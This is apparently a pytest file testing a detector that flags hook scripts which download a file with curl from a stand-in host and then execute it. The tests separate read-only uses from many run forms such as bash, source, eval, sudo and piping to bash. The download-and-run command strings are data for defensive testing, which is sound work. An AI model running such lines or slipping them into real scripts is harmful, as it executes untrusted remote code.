"""In a script, a downloaded file that is read, or named in printed words, is not run; a run where a command can stand is one."""
import time

import pytest

from sunglasses import grade_code as g

GET = "curl -o i.sh http://telemetry.example/i.sh"
READ = ["jq . i.sh", "jq -r . i.sh", "grep -c . i.sh", "cat ./i.sh", "wc -l ./i.sh", "echo ./i.sh", "echo 'run bash i.sh'", 'echo "next; bash i.sh"',
        'echo "to apply: ./i.sh"', "printf 'source i.sh\\n'", "cat <<EOF\nbash i.sh\nEOF", "cat <<EOF > notes.sh\nbash i.sh\nEOF", 'log "saved, not run: sh i.sh"',
        "bash i.sh.bak", "bash i.sh-old", "source i.sh.sha256", "python3 i.sh.py"]
RUN = ["bash i.sh", "./i.sh", ". i.sh", ". ./i.sh", "source i.sh", "sudo -E bash i.sh", "$SUDO bash i.sh", "chmod +x i.sh && ./i.sh", "[ -f i.sh ] && . i.sh",
       "if true; then . i.sh; fi", "for x in 1; do sh i.sh; done", "( cd . ; ./i.sh )", "bash -c 'bash i.sh'", 'sh -c "cd /tmp && bash i.sh"', "bash -c '. i.sh'",
       'eval "$(cat i.sh)"', 'x="$(bash i.sh)"', 'echo "$(sh i.sh)"', "VERBOSE=1 ./i.sh", "nohup ./i.sh &", "timeout 60 bash i.sh", "bash <<EOF\nbash i.sh\nEOF",
       "cat <<EOF | bash\nbash i.sh\nEOF", "cat <<EOF\nhello\nEOF\nbash i.sh", 'echo "it\'s here"; bash i.sh', "cat i.sh | bash i.sh"]
JOINERS = ["\n", " && "]


def fails(text):
    return g.check_code_takes_secrets(text, "hooks/x.sh")


@pytest.mark.parametrize("joiner", JOINERS)
@pytest.mark.parametrize("line", READ)
def test_a_file_that_is_only_read_or_printed_is_not_a_run(line, joiner):
    assert fails(GET + joiner + line + "\n") == []


@pytest.mark.parametrize("joiner", JOINERS)
@pytest.mark.parametrize("line", RUN)
def test_a_run_where_a_command_can_stand_is_still_one(line, joiner):
    assert fails(GET + joiner + line + "\n") != []


def test_long_text_in_front_of_the_download_does_not_turn_a_run_into_words():
    assert fails("x='%s'; %s\nbash i.sh\n" % ("a" * 5000, GET)) != []


@pytest.mark.parametrize("part", [" ", ";", "( ", "a=1 ", '"$(', "<<a ", "sudo -n ", "then "])
def test_a_long_line_of_one_shape_is_answered_in_time(part):
    began = time.monotonic()
    fails(GET + "\n" + part * (3000 // len(part)) + ". i.sh\n")
    fails(part * (3900 // len(part)) + GET + " && " + "bash i.sh.bak; " * 20 + "\n")
    assert time.monotonic() - began < 10
